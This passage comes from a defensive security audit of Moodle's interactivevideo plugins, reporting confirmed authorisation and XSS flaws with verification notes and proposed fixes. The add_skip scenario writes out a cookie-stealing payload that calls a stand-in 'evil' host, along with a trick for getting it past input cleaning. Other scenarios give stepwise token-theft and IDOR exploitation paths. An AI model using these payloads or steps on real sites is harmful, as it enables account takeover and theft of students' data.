**How it fails:** A teacher in a course adds a rich-text interaction whose body contains a script tag; `format_content()` renders it with noclean/trusttext, so it executes. A student opens the activity in the Moodle app: the WebView loads view.php with `&token=<student's mobile token>` and the token is also inlined in the AMD init call. The teacher's script reads `location.search` (or the init argument) and POSTs the token to an external host. The teacher now holds a 12-week bearer credential for that student's account and can call any mobile web service as them — and, via the previous finding, turn it into a full browser session. A site operator with read access to the Apache access log obtains the same tokens for every user who has ever opened an interactive video in the app, with no code execution at all.

<details><summary>Verification</summary>

Traced end to end; the core claim holds, with two detail corrections and one amplifier the candidate understated.

**Token really is minted and put in a URL.** /Users/uaiblaine/dev/moodle-mod_interactivevideo/classes/output/mobile.php:45 puts `self::create_token()` into the template context. `create_token()` (mobile.php:63-68) fetches the MOODLE_OFFICIAL_MOBILE_SERVICE row and calls `external_generate_token_for_current_user()`, which is `\core\external\util::generate_token_for_current_user()` (/Users/uaiblaine/dev/moodle-501/public/lib/external/classes/util.php:336) and returns/creates an EXTERNAL_TOKEN_PERMANENT token — the same credential the Moodle app authenticates with. /Users/uaiblaine/dev/moodle-mod_interactivevideo/templates/mobile.mustache (last line) renders it as `...view.php?mobileapp=1&iframe=1&id=<% cmid %>&lang=<% lang %>&token=<% token %>` inside `<core-iframe>`, so every mobile view of every interactive video sends a permanent bearer credential as a GET parameter to the Moodle web server — logged verbatim by Apache and any reverse proxy, and kept in WebView history. CWE-598, no code execution needed.

**Core's own precedent confirms this is a defect, not a style quibble.** Core deliberately stopped putting WS tokens in URLs: /Users/uaiblaine/dev/moodle-501/public/tokenpluginfile.php:49 uses `require_user_key_login('core_files', null, $token)` — a scoped user key, not the WS token. The only core paths that mint a mobile token are login/token.php and admin/tool/mobile/launch.php (custom-scheme handoff); no core `\<component>\output\mobile` handler mints one.

**DOM copy confirmed, with a scope correction.** view.php:51 reads `token` (required_param) only inside `if ($iframe && !isloggedin())` (view.php:50-56), and view.php:528 passes `$token ?? ''` into `$PAGE->requires->js_call_amd('mod_interactivevideo/viewannotation','init', …)`, which serialises it into inline JS. So the DOM copy exists on the first (unauthenticated) webview load; the URL carries it on every load, and `location.search` is readable by any script in that document regardless. amd/src/viewannotation.js:354/369/384 forwards it on ajax.php POSTs (method "POST", so no extra log leak there), and ajax.php:30 is the only occurrence of `token` in that file — read into `$token` and never used. Dead parameter, pure exposure. Confirmed.

**Correction to the XSS delivery vector (does not change the verdict).** Interaction bodies are NOT rendered through `interactivevideo_util::format_content()` — that helper (locallib.php:174-184) is reached only from the `format_text` action at ajax.php:54. The teacher-authored richtext body is rendered at plugins/richtext/classes/main.php:203-204 with `$options->noclean = true;`, which bypasses `clean_text()` unconditionally (core would only permit that for a holder of moodle/site:trustcontent under trusttext). So a plain course teacher's script tag executes in the view.php document and can read `location.search` or the init argument. The failure scenario holds; only the file:line cited for it is wrong.

**Amplifier the candidate mentions only in passing.** A stolen token is not merely WS access: mobile.php:77-97 `login_after_validate_token()` looks the token up and calls `complete_user_login($user)` with no sesskey, no device binding, no rate limit, reached from view.php:50-56 by anyone who can request `view.php?id=<cmid>&iframe=1&token=<victim token>`. The leak equals full interactive session takeover, including for a passive access-log reader, for every user who ever opened an interactive video in the app.

**The secondary claim survives but is conditional.** `tool_mobile\external::get_content()` (/Users/uaiblaine/dev/moodle-501/public/admin/tool/mobile/classes/external.php:399-421) does `call_user_func_array` with no auth of its own — its docblock at lines 389-390 explicitly says the callback is responsible for the security checks — and `mobile_module_view()` performs no require_login, no validate_context, no capability check, using `$args->cmid`/`$args->applang` unvalidated. But `generate_token_for_current_user()` does enforce the mobile service's `requiredcapability` and `restrictedusers` (util.php:341-364), so the "restricted custom service token escalates to a full mobile token" path only works where the mobile service is unrestricted — which is the default, so it is real but contingent on an admin having built such a service.

**Trap check.** The cmid-means-instance-id trap does not apply: the app's CoreCourseModuleDelegate supplies course_modules.id, view.php consumes it via `get_coursemodule_from_id()` (view.php:39), and `login_after_validate_token($token, $cm->id)` uses `context_module::instance($cm->id)` correctly. Also verified the stray `contextid` key in that SQL's params array is harmless — `fix_sql_params` only throws when placeholders outnumber params (moodle_database.php:957-962) — so the feature is genuinely live, not dead code.

**Duplication confirmed:** identical at /Users/uaiblaine/dev/moodle-mod_flexbook/classes/output/mobile.php:45 and its templates/mobile.mustache.

Severity high, not critical: the passive vector needs log or proxy access, and the active vector needs a teacher-level actor (whom Moodle already grants RISK_XSS) — but the persistence (permanent token, survives logout) plus the token-to-session conversion push it well past a normal course-scoped XSS.

</details>

---

### ivplugin_skipsegment_add_skip writes an interaction row into an activity chosen by the caller, while checking capability in a different context

**Where:** `plugins/skipsegment/classes/external/add_skip.php:79`  
**Verdict:** CONFIRMED

`add_skip::execute()` checks `require_capability('mod/interactivevideo:edit', $context)` on the caller-supplied `contextid` (lines 62-64), then json_decodes the separate `skipdata` parameter and inserts it wholesale: `$DB->insert_record('interactivevideo_items', (object)$data)` (line 79). Nothing ties `$data` to `$context`.

The client (plugins/skipsegment/amd/src/main.js:129-147) supplies `annotationid`, `courseid`, `cmid`, `type`, `title`, `timestamp`, `intg1/2`, `hascompletion` and `advanced` inside that JSON. Per the schema in db/install.xml, `interactivevideo_items.annotationid` is the owning interactivevideo instance id — so `annotationid` alone decides which activity the new interaction lands in, and it comes from the request body. `$DB->insert_record()` silently drops unknown keys but accepts every real column (moodle-501/public/lib/dml/pgsql_native_moodle_database.php), so `xp`, `completiontracking`, `char1-3`, `text1-3`, `intg1-3`, `displayoptions` and `contentid` are all settable too.

The function is registered with `'ajax' => true` and `'services' => [MOODLE_OFFICIAL_MOBILE_SERVICE]` (plugins/skipsegment/db/services.php), so it is reachable both from the browser and with any mobile token. `mod/interactivevideo:edit` is an editingteacher/manager archetype capability (db/access.php:41-49), i.e. every teacher on the site holds it somewhere.

No stored-XSS claim here: `skipdata` is `PARAM_TEXT`, and `\core\param::clean_param_value_text()` strips tags. The impact is content injection and grade/completion manipulation, not script execution. No event is emitted for the write either, so the insert leaves no audit trail.

**How it fails:** A teacher who owns one sandbox course reads `annotationid` values for a victim activity in another course (sequential instance ids; or simply iterates). They call `ivplugin_skipsegment_add_skip` with `contextid` = their own course module context — where they legitimately hold `mod/interactivevideo:edit` — and `skipdata` = `{"annotationid":<victim instance>,"courseid":<victim course>,"cmid":<victim cm>,"type":"skipsegment","timestamp":0,"title":"…","hascompletion":1,"xp":0,"completiontracking":"manual"}`. The capability check passes against their own context and the row is inserted into the victim's activity. With `hascompletion` set, the new item joins the victim activity's completion denominator, so every enrolled student's completion percentage — and the grade derived from it — silently drops. Setting a large `timestamp` range with `type` values the victim activity does not otherwise use also breaks its editor and player for the owning teacher.

<details><summary>Verification</summary>

CONFIRMED. The failure scenario holds end to end.

**The check and the write target are unrelated.**
`plugins/skipsegment/classes/external/add_skip.php:61-64` derives the authorisation object entirely from the caller:
```php
$context = \context::instance_by_id($contextid);
self::validate_context($context);
require_capability('mod/interactivevideo:edit', $context);
```
`$context` is never used again. Lines 66-79 then decode the *separate* `skipdata` parameter and insert it wholesale:
```php
$data = json_decode($skipdata, true);
...
$data['id'] = $DB->insert_record('interactivevideo_items', (object)$data);
```
Nothing correlates `$data['annotationid']` / `$data['cmid']` / `$data['courseid']` with `$context`. This is the exact anti-pattern the CLAUDE.md rule names ("authorisation must be derived from the object being acted on, never from a caller-supplied contextid"), and it is the same shape as the already-fixed ajax.php IDORs — but this file is an `external_api` class in a sub-plugin, outside the ajax.php sweep, so it was not covered.

**The cmid-means-instance-id trap does not rescue it — it makes the finding sharper.**
The trap says `interactivevideo_items.annotationid` is the interactivevideo *instance* id, not `course_modules.id`, and that `db/install.xml:70` documents it wrongly as a FK to `interactivevideo`… which here is actually correct: `install.xml:70` declares `annotationid → interactivevideo.id`. The runtime confirms it: `lib.php:408` deletes `interactivevideo_items` by `annotationid` inside instance deletion; `locallib.php:100` and `custom_completion.php:87-89` both fetch items with `['annotationid' => $cm->instance]`. So `annotationid` alone decides which activity owns the new row, and it arrives in the request body (`plugins/skipsegment/amd/src/main.js:135` sends `annotationid: self.interaction`). The candidate got the direction right.

**Reachability.**
- `plugins/skipsegment/db/services.php:31-37` registers it with `'ajax' => true` and `'services' => [MOODLE_OFFICIAL_MOBILE_SERVICE]`, so browser (with sesskey, which an authenticated attacker has) and mobile token both work.
- `db/access.php:41-50` gives `mod/interactivevideo:edit` to the `editingteacher` and `manager` archetypes, so every teacher holds it in at least one context and can present that context as `$contextid`. The result is a site-wide horizontal write: any teacher can inject interaction rows into any interactivevideo instance in any course.
- `$DB->insert_record()` (`moodle-501/public/lib/dml/pgsql_native_moodle_database.php:1176-1195`) drops unknown keys but accepts every real column, so `xp`, `hascompletion`, `completiontracking`, `type`, `timestamp`, `contentid`, `char1-3`, `text1-3`, `intg1-3`, `displayoptions` and `contextid` are all attacker-set.
- No event is emitted, unlike the sibling write paths that now fire `interaction_created` (`classes/event/interaction_created.php`).

**Impact verified, not assumed.** `classes/completion/custom_completion.php:93-106` builds the completion denominator from exactly these rows, filtering on `hascompletion == 1 || type == 'skipsegment'`, so an injected row with `hascompletion => 1` really does dilute every enrolled student's completion percentage in the victim activity.

**Two corrections to the candidate, neither fatal:**
1. The impact is not instantaneous. `add_skip` never invalidates the `iv_items_by_cmid` MUC cache, which both `locallib.php:97-102` and `custom_completion.php:83-90` read. The injected row surfaces once anything else purges that instance's key — `ajax.php:170-171` (item delete), the `update_ivitems_cache` action at `ajax.php:534-540`, `lib.php:409`/`lib.php:867`, or a cache purge. That is a delay, not a mitigation; the row is in the database immediately and every uncached reader (backup, reports, `download_annotations`) sees it at once.
2. The candidate's XSS disclaimer is correct and I verified it rather than taking it: `PARAM_TEXT` → `\core\param::clean_param_value_text()` (`moodle-501/public/lib/classes/param.php:838-870`) ends in `strip_tags()`, so no markup survives, but plain JSON passes through untouched and decodes fine. Integrity/content-injection only, no script execution.

Minor extras noticed while verifying: `db/services.php:34` declares `'type' => 'read'` for a function that writes (read-replica routing hint is wrong), and `add_skip.php:67-73` reads `interactivevideo_defaults` for a caller-supplied `courseid`, a small cross-course read of that course's `advanced` defaults.

Severity kept at high: it is a cross-course integrity write reachable by any editingteacher on the site, with student-visible grade and completion consequences and no audit trail. Not critical — the actor must already be trusted staff, the write is blind, and the injected rows are eventually visible in the victim's editor.

Fix shape, matching the rest of the remediated codebase: ignore `$contextid` for authorisation, resolve the target with `interactivevideo_util::resolve_instance_context($data['annotationid'])`, `require_capability('mod/interactivevideo:edit', $modulecontext)` on that, rebuild `courseid`/`cmid`/`contextid` from the resolved `$cm` rather than the payload, restrict the accepted keys to an allowlist (as `QUICK_EDIT_ALLOWED_COLUMNS` already does at `locallib.php:65`), invalidate `iv_items_by_cmid`, and fire `interaction_created`.

</details>

---

### local_ivform_get_log has no authentication, login or capability check and takes userid as a parameter

**Where:** `/Users/uaiblaine/dev/moodle-local_ivform/classes/external/get_log.php:61`  
**Verdict:** CONFIRMED

execute() calls validate_parameters() and then goes straight to $DB->get_record('interactivevideo_log', ['userid' => $params['userid'], 'cmid' => ..., 'annotationid' => ..., 'char1' => 'form']). There is no require_login(), no validate_context(), no require_capability(), and the caller-supplied $contextid is used only to build pluginfile URLs, never to authorise. db/services.php:31-37 registers it with 'ajax' => true and MOODLE_OFFICIAL_MOBILE_SERVICE, so it is reachable from /lib/ajax/service.php with only a session. The returned record is the whole interactivevideo_log row (text1/text2/text3 = the other user's form answers) plus rewritten pluginfile URLs for their uploaded files. Found while tracing which file areas the mod's backup annotates; strictly outside the backup/restore surface I was assigned, reported here so it can be routed. The sibling local_ivform_download_submission_files (download_submission_files.php:69) is the same shape: no login/context/capability check, it zips mod_interactivevideo/text1 files for any submissionid and contextid the caller names.

**How it fails:** Any authenticated user (a student, or a user enrolled in an unrelated course) POSTs to /lib/ajax/service.php with methodname local_ivform_get_log and {userid: <victim>, cmid: <instance id>, annotationid: <item id>, contextid: <module context>}. The response contains the victim's full form submission text and pluginfile URLs for their uploaded files; feeding those file names to local_ivform_download_submission_files returns the files themselves. cmid/annotationid/userid are small sequential integers, so the whole cohort is enumerable.

<details><summary>Verification</summary>

Traced end to end; the failure scenario holds, with one framing correction on the title.

**1. The endpoint really has no authorisation.**
`/Users/uaiblaine/dev/moodle-local_ivform/classes/external/get_log.php:61-80` — `execute()` calls `self::validate_parameters(...)` at :63 and then goes straight to `$DB->get_record($table, ['userid' => $params['userid'], 'cmid' => $params['cmid'], 'annotationid' => $params['annotationid'], 'char1' => 'form'])` at :75-80. No `require_login()`, no `validate_context()`, no `require_capability()`. `$contextid` is used only at :85, :93, :101 as the argument to `file_rewrite_pluginfile_urls()` — never to authorise. A grep for `require_login|require_capability|validate_context|has_capability|require_sesskey` across all of `local_ivform` returns hits only in `classes/submitform_form.php` (:182, :184, :1339, :1345) and `classes/form_fields/base.php` (:61-64, :239) — nothing in `classes/external/`.

**2. It is reachable.**
`/Users/uaiblaine/dev/moodle-local_ivform/db/services.php:31-37` registers `local_ivform_get_log` with `'ajax' => true` and `MOODLE_OFFICIAL_MOBILE_SERVICE`, and does **not** set `'loginrequired' => false`. Core (`lib/external/classes/external_api.php:216-225`) therefore enforces `isloggedin()` + `require_sesskey()` on the `/lib/ajax/service.php` path — so the candidate's *title* ("no authentication") is loose: an attacker needs a live session and its own sesskey, both of which `core/ajax` supplies for any logged-in user (including a guest where guest access is enabled). Core supplies **no** context or capability check, which is the part that matters. The `failure_scenario` as written ("Any authenticated user POSTs…") is exactly right.

**3. The cmid trap is applied correctly.**
`interactivevideo_log.cmid` is the instance id, not `course_modules.id`, and the candidate's scenario says `cmid: <instance id>`. Confirmed at the write site: `classes/submitform_form.php:992` does `$data['cmid'] = (int)$data['annotationid'];` for the non-flexbook branch, and the JS builds the read args the same way — `amd/src/form_context.js:58` `cmid: isflexbook ? self.cm : annotation.annotationid`. Getting this backwards would have made the finding unexploitable; it is not backwards. (It also does not gate anything, since no lookup is used for authorisation at all.)

**4. The data returned is another user's submission.**
`classes/submitform_form.php:1103-1110` sets `$text1 = json_encode($data); … $data->text1 = $text1; $data->char1 = 'form';` — `text1` is the JSON of the entire submitted form. `get_log.php:109` returns `json_encode($record)`, the whole row, with `PARAM_RAW` returns (`:120`), so `clean_returnvalue` strips nothing.

**5. Cross-user read is the designed use, which is why the missing gate is fatal.**
`amd/src/main.js:843` and `amd/src/fbmain.js:175` call `fetchSubmissionLog(ctx, userid)` with an arbitrary `userid` from the teacher report view — the endpoint exists to read other people's submissions. Nothing anywhere distinguishes the teacher path from a hand-rolled request.

**6. The sibling is the same shape and is the file-exfiltration half.**
`classes/external/download_submission_files.php:69-95` — `validate_parameters` at :73, then `$fs->get_area_files($contextid, $filecomponent, 'text1', $submissionid, …)` at :85 with a caller-supplied `$contextid` and `$submissionid`, no login/context/capability check. The `submissionid == 0` branch (:88-95, :103-126) iterates a caller-supplied JSON list of submission ids. The result is zipped into the *caller's own* draft area (:140-155, :175-192) and returned as a URL, so the attacker downloads it as themselves. Component is pinned to `mod_interactivevideo`/`mod_flexbook`, so the reach is "every form attachment on the site" rather than "every file on the site".

Also noted in passing (not the finding, but it widens reach): `get_log.php:47` `'isflexbook' => new external_value(PARAM_BOOL, VALUE_DEFAULT, false)` puts `VALUE_DEFAULT` in the `$desc` slot and `false` in `$required`; it happens to still resolve to an optional param, and setting it true swings both endpoints onto `flexbook_log` / `mod_flexbook`, so the same hole covers `mod_flexbook` data.

**Severity.** Downgraded critical → high. It is a genuine horizontal IDOR exposing every user's free-text form answers and uploaded files across every course, trivially enumerable (small sequential `userid`/instance/item ids). But it needs an authenticated session, is read-only, and grants no write, no privilege escalation and no admin path — the tier below the SQLi and the destructive completion IDORs already closed in this fork.

Recommended fix, same shape as the `ajax.php` remediation already in `mod_interactivevideo`: derive the course module from the log row's own `cmid` via `get_coursemodule_from_instance('interactivevideo', $record->cmid)`, `require_login($cm->course, false, $cm)`, `validate_context($context)`, and allow the read only when `$params['userid'] == $USER->id` or the caller holds a grading/report capability on that context — then rewrite pluginfile URLs against the *derived* context, not the supplied one. `download_submission_files.php` needs the same derivation from each `submissionid`'s log row, rejecting any id whose row resolves to a different module than the first.

</details>

---

### interactivevideo_pluginfile() has no filearea allowlist and no ownership check, so learner log attachments are served to any course member

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/lib.php:497`  
**Verdict:** CONFIRMED

The function accepts whatever $filearea the URL names. For 'public' and 'posterimage' it skips require_login() entirely (unauthenticated fetch); for everything else it does require_login($course, true, $cm) and nothing more, then serves $fs->get_file($context->id, 'mod_interactivevideo', $filearea, $itemid, ...). The per-learner areas 'attachments', 'text1', 'text2' and 'text3' are keyed by interactivevideo_log.id (confirmed by backup_interactivevideo_stepslib.php:138-141 annotating them with itemid 'id', and by locallib.php:2039-2042 deleting them by $log->id). Nothing checks that the log row belongs to $USER or that the caller holds mod/interactivevideo:viewreport. This chains with the local_ivform finding above, which hands out the file names.

**How it fails:** A student enrolled in the course requests /pluginfile.php/<module context id>/mod_interactivevideo/attachments/<other student's log id>/<filename> and receives the other student's uploaded submission. Log ids are sequential; file names are obtainable from local_ivform_get_log, which needs no capability.

<details><summary>Verification</summary>

Traced end to end; the finding survives adversarial reading.

**The serving side.** /Users/uaiblaine/dev/moodle-mod_interactivevideo/lib.php:495-517. The whole body is: skip require_login for 'public'/'posterimage' (lib.php:497-499), otherwise require_login($course, true, $cm) (lib.php:498), then array_shift($args) as $itemid (lib.php:501) and $fs->get_file($context->id, 'mod_interactivevideo', $filearea, $itemid, ...) (lib.php:510) straight into send_stored_file (lib.php:516). No filearea allowlist, no row load, no $USER->id comparison, no mod/interactivevideo:viewreport. interactivevideo_get_file_areas() at lib.php:448-458 exists but is never consulted by the serving function.

**Core does not backstop it.** /Users/uaiblaine/dev/moodle-501/public/lib/filelib.php:5309-5316: for a mod_* component core resolves the cm, handles 'intro' itself, then calls $filefunction($course, $cm, $context, $filearea, $args, ...) and delegates entirely - no per-file authorisation. Contrast core's own grade handler at filelib.php:4566-4573, which does exactly the missing check ($USER->id == $grade->userid, else moodle/grade:viewall). That is the pattern this function omits.

**The itemid really is a learner log id - and the cmid trap does not save it.** backup/moodle2/backup_interactivevideo_stepslib.php:137-140 annotates attachments, text1, text2, text3 with itemid 'id' on the interactivevideo_log element (source table set at line 132), while the item-side areas are deliberately prefixed itext1/2/3 at backup_interactivevideo_stepslib.php:152-154 ("Use i prefix to avoid conflict with the log"). Deletions agree: locallib.php:1627-1630, locallib.php:2044-2047 and ajax.php:163-166 all delete text1/text2/text3/attachments by $log->id. So the itemid namespace here is interactivevideo_log.id, which is per-user (interactivevideo_log.userid). This is an itemid, not a cmid, so the instance-id-vs-course_modules-id trap does not apply and does not neutralise the finding.

**Something actually writes learner files there.** /Users/uaiblaine/dev/moodle-local_ivform/classes/submitform_form.php:1094-1100: file_save_draft_area_files($newdraftitemid, $data['contextid'], $filecomponent, 'text1', $data['id']) with $filecomponent = 'mod_interactivevideo' and $data['id'] the log row id. These are student form-submission uploads sitting in the module context under mod_interactivevideo/text1/<log id>/.

**The discovery oracle is real and unguarded.** /Users/uaiblaine/dev/moodle-local_ivform/classes/external/get_log.php:60-107 takes userid as a caller-supplied parameter, does validate_parameters and nothing else - no require_login, no validate_context, no require_capability - reads the log row for that arbitrary user and runs file_rewrite_pluginfile_urls(..., 'text1', $record->id) at get_log.php:80-88, returning fully-formed pluginfile URLs (context id, filearea, log id, exact filenames). db/services.php:31-37 registers it ajax => true with no 'capabilities' key. So the filename requirement - the one precondition that could have made this theoretical - is satisfied by a call any authenticated course participant can make.

**Full path.** Student enrolled in the course calls local_ivform_get_log with a peer's userid, receives that peer's text1 JSON with rewritten /pluginfile.php/<ctx>/mod_interactivevideo/text1/<peer log id>/field-N_<file> URLs, GETs one, and interactivevideo_pluginfile passes require_login($course, true, $cm) (the attacker legitimately can view the cm) and streams the peer's uploaded submission.

**Two corrections to the candidate, neither fatal.** (1) 'attachments' is declared (lib.php:453), deleted (locallib.php:1627, 2044; ajax.php:163) and backed up (backup stepslib:137), but I found no writer anywhere in this tree or the 15 local_iv* repos - the concrete exposure is text1 (and text2/text3 by the same keying), not attachments. (2) The public/posterimage unauthenticated skip at lib.php:497 is a separate, weaker issue: posterimage is itemid 0 activity artwork shown on course listings (mod_form.php:639, manage.php:207-221) and plausibly intentional; I found no writer for a 'public' area under the mod_interactivevideo component (locallib.php:1797 and plugins/contentbank/classes/main.php:219 read contentbank/public in the course context, a different component). Neither correction touches the failure scenario, which holds via text1.

Severity high, not critical: it requires enrolment in the course and does not cross course boundaries (the file lookup is pinned to $context->id from the URL, so only logs of the same activity are reachable). Within that boundary it is capability-free disclosure of other students' submitted files, i.e. personal data. The fix belongs in interactivevideo_pluginfile: allowlist the fileareas, and for the log-keyed ones load interactivevideo_log by $itemid, verify cmid == $cm->instance (instance id, per the codebase trap) and then $log->userid == $USER->id || has_capability('mod/interactivevideo:viewreport', $context). Fixing only local_ivform_get_log would close the oracle but leave the file endpoint open to log-id enumeration by anyone who learns a filename another way.

</details>

---

### add_skip inserts a caller-supplied row into any interactivevideo activity site-wide (cross-course content injection)

**Where:** `plugins/skipsegment/classes/external/add_skip.php:62`  
**Verdict:** CONFIRMED

execute() checks `mod/interactivevideo:edit` on the *caller-supplied* `contextid` (lines 62-64), then json_decodes the separate `skipdata` blob and inserts it wholesale into `interactivevideo_items` (lines 66-79) without ever comparing it against that context. Every column that decides where the row lands and what it is comes from the payload: `annotationid`, `contextid`, `courseid`, `cmid`, `type`, `title`, `content`, `xp`, `hascompletion`, `advanced`. The JS proves the shape (plugins/skipsegment/amd/src/main.js:129-155 sends contextid, type, courseid, cmid, annotationid inside the JSON string). Nothing constrains `type` to 'skipsegment', so the row can claim to be any installed content type.

Delivery is confirmed: interactivevideo_util::get_items() (locallib.php:100) selects purely on `annotationid` — `$DB->get_records('interactivevideo_items', ['annotationid' => $interactivevideo])` — so the row's own contextid does not even have to match; the injected item is served to the victim activity's learners. If it is planted as `type` = richtext, ivplugin_richtext\main::get_content() renders `content` through format_text with `$options->noclean = true` (plugins/richtext/classes/main.php:203-204), so the injected HTML/script executes for every student and teacher in the victim course — an actor with no capability whatsoever in that module. Planted as `type` = contentbank with an arbitrary `contentid`, it chains into the content-bank read below.

This is the exact pattern the hardened ajax.php avoids: every other write derives its module and context from the object (interactivevideo_util::resolve_instance_context / resolve_item_context). The fix is to resolve the module from `skipdata['annotationid']`, require the capability on *that* context, and build the insert from an allowlist of skipsegment columns rather than from the decoded blob. Two lesser defects in the same function: db/services.php:34 declares this write as `'type' => 'read'`, and no event is emitted for a row creation, unlike the destructive actions in ajax.php.

**How it fails:** A teacher holding mod/interactivevideo:edit in one activity of course A calls ivplugin_skipsegment_add_skip via /lib/ajax/service.php with contextid = their own module context (passes the check) and skipdata = {"annotationid": <instance id of an activity in course B>, "contextid": <course B module contextid>, "courseid": <course B>, "type": "richtext", "title": "x", "timestamp": 1, "content": "<img src=x onerror=fetch('//evil/'+document.cookie)>", "hascompletion": 1, "xp": 100}. The row is inserted into course B's activity, get_items() returns it to every learner there, richtext renders it with noclean=true, and the script runs in the browser of course B's students and teachers. The same call with hascompletion/xp set also silently changes every student's completion denominator and XP in an activity the caller cannot administer.

<details><summary>Verification</summary>

I tried to refute this and could not. The core defect is exactly as described, and every link in the delivery chain checks out. One mechanical correction to the sample payload (see point 5) — it does not save the endpoint.

**1. The authorisation is on a caller-supplied context and is never tied to the write.**
`/Users/uaiblaine/dev/moodle-mod_interactivevideo/plugins/skipsegment/classes/external/add_skip.php:61-64` resolves `\context::instance_by_id($contextid)` from the second WS argument, `validate_context()`s it and requires `mod/interactivevideo:edit` on it. Lines 66-79 then `json_decode($skipdata)` — a completely separate argument — and pass the decoded blob straight to `$DB->insert_record('interactivevideo_items', (object)$data)`. Nothing between line 64 and line 79 compares `$data['annotationid']`, `$data['cmid']`, `$data['courseid']` or `$data['contextid']` against the context that was authorised. There is no allowlist of columns and no constraint that `type === 'skipsegment'`.

`$DB->insert_record()` silently drops keys that are not columns, so the payload cannot crash; it can set every real column of `interactivevideo_items` (`db/install.xml:36-64`: `annotationid`, `courseid`, `cmid`, `contextid`, `type`, `title`, `content`, `contentid`, `xp`, `hascompletion`, `char1-3`, `text1-3`, `intg1-3`, `advanced`, …). The only server-set fields are `timecreated`/`timemodified` (77-78) and an `advanced` override read from `interactivevideo_defaults` keyed by the *payload's* `courseid` (67-73) — which is itself caller-chosen.

Contrast with every hardened write in `ajax.php`, e.g. `ajax.php:539` (`update_ivitems_cache`) which does `interactivevideo_util::resolve_instance_context($cmid)` before `require_capability`. This endpoint is the outlier; it was never in scope of the earlier `ajax.php` sweep, which is why it survived.

**2. The cmid trap does not rescue it — the candidate applies it correctly.**
Delivery keys on `annotationid`, and `annotationid` is the interactivevideo *instance* id, not `course_modules.id`. `interactivevideo_util::get_items()` at `/Users/uaiblaine/dev/moodle-mod_interactivevideo/locallib.php:100` is `$DB->get_records('interactivevideo_items', ['annotationid' => $interactivevideo])` with no `courseid`/`contextid`/`cmid` predicate whatsoever; `lib.php:866-870` repeats the same lookup with `['annotationid' => $cm->instance]`. The candidate's scenario sets `annotationid` to the victim activity's instance id, which is exactly the key that is read back. The row's own `contextid`/`cmid`/`courseid` are never consulted for delivery, so the mismatch the attacker creates is invisible.

**3. The privilege boundary crossed is real.**
`mod/interactivevideo:edit` is `CONTEXT_MODULE`, archetypes `manager` + `editingteacher` (`db/access.php:41-49`). So the actor must be an editing teacher/manager somewhere — not any authenticated user, and not a student. But holding it in one module of course A grants the write into any interactivevideo instance site-wide, including courses where the actor has no role at all. Course isolation between teachers is a genuine Moodle boundary. Reachable over `/lib/ajax/service.php` (`'ajax' => true`, `db/services.php:35`); core enforces login + sesskey for it (`moodle-501/public/lib/external/classes/external_api.php:216-225`), both of which the actor legitimately has.

**4. The XSS chain does complete.**
`interactivevideo_output_fragment_getcontent()` (`lib.php:1302-1343`) is the hardened learner render path: it loads the row by id, derives the cm from `$item->annotationid` (1313), requires only `mod/interactivevideo:view` (1316), rebuilds `$arg` from the row (1323) and resolves the handler from `$item->type` (1336-1342). Because the injected row *does* belong to the victim instance, all of that hardening agrees with the attacker. For `type = 'richtext'`, `plugins/richtext/classes/main.php:203-204` sets `$options->noclean = true` and calls `format_text`. I checked core: `moodle-501/public/lib/classes/formatting.php:186-197` — `noclean` maps to `$clean = false` and `clean_text()` at line 232 is skipped; only `$CFG->forceclean` (off by default) overrides it. So injected HTML executes for every learner and teacher who opens the victim activity.

**5. Correction to the sample payload — encoding, not a refutation.**
`skipdata` is declared `PARAM_TEXT` (`add_skip.php:42`), and core passes the *cleaned* params to `execute()` (`external_api.php:227-233`, then `call_user_func_array` on the validated `$params`). `PARAM_TEXT` ends in `strip_tags()` (`moodle-501/public/lib/classes/param.php:838-900`), so the literal `<img src=x onerror=…>` in the stated scenario is stripped from the JSON string before `json_decode`. The bypass is trivial: the cleaning runs on the JSON *string*, before decoding, so `<img src=x onerror=…>` contains no `<`/`>` for `strip_tags` to see, and `json_decode` at line 66 restores them. Everything else in the scenario — arbitrary `annotationid`, `type`, `contentid`, `xp`, `hascompletion` — is plain ASCII and passes `PARAM_TEXT` untouched, so the non-XSS impact (silently changing another course's completion denominator, XP, and interaction set) needs no trick at all.

**6. Two minor caveats worth recording, neither of which blocks exploitation.**
`get_items()` caches by instance id (`locallib.php:97-102`, `db/caches.php:37-42`, MODE_APPLICATION, no TTL) and `add_skip` never invalidates it, so if the victim instance already has a warm cache entry the row appears only after the next purge — any legitimate edit in that activity, `update_ivitems_cache`, or a site cache purge. If the entry is cold (common), it is served immediately. Separately, `lib.php:878-882` filters by `enablecontenttypes` on the activity-card path only; `locallib.php:94` does not filter, so the player path is unaffected.

The two lesser defects the candidate notes also check out: `db/services.php:34` declares this write as `'type' => 'read'`, and no event is emitted, unlike the destructive actions in `ajax.php` (e.g. `ajax.php:172-176`).

Severity: downgraded critical → high. The impact is severe (cross-course stored XSS reaching admins who open the victim course, plus silent grade/completion tampering), but it requires an editing-teacher account rather than an unauthenticated or any-authenticated actor, which is the bar the other critical findings in this fork met.

Fix shape: derive the module from `$data['annotationid']` via `interactivevideo_util::resolve_instance_context()`, `require_capability('mod/interactivevideo:edit', $thatcontext)`, then build the insert from an allowlist of skipsegment columns with `type`, `courseid`, `cmid` and `contextid` written from the resolved cm rather than the payload; invalidate `iv_items_by_cmid` for that instance; emit a creation event; and change `db/services.php:34` to `'type' => 'write'`.

</details>

---

### Learner-supplied reportView string is rendered as HTML in the instructor report

**Where:** `plugins/contentbank/amd/src/util.js:354`  
**Verdict:** CONFIRMED

renderReportView() splits `details.reportView` on '|' and interpolates the pieces into markup with no escaping: rdata[0..2] land inside a single-quoted `data-bs-title='...'` on an element that also carries `data-bs-html="true"` (lines 361-366), and rdata[3] lands inside `<i class="${rdata[3]}">` (line 367). DataTables inserts the returned string as cell HTML (amd/src/report.js:344-400).

That string is written by the learner's own browser and stored verbatim. plugins/contentbank/amd/src/main.js:200-204 builds `details.reportView = '##' + ... ` and posts it inside `completiondetails`; ajax.php:206 reads it as PARAM_RAW, and interactivevideo_util::save_progress validates only `id` (numeric, gradable, belongs to this activity) and clamps `xp` (locallib.php:581-600) before appending the client's JSON string unchanged at locallib.php:644 (`$cdetails[] = $completiondetails;`). No field of reportView is server-derived, and a learner need not use the plugin's JS at all — they can post any string.

The generic fallback branch in amd/src/report.js:386 interpolates the same untrusted `${reportView}` raw, so the fix cannot be confined to this file: either stop storing a client-authored render string (recompute it server-side from the validated numbers) or escape it at every render site. Anchored here because this is the subplugin under review and its version widens the surface with data-bs-html="true".

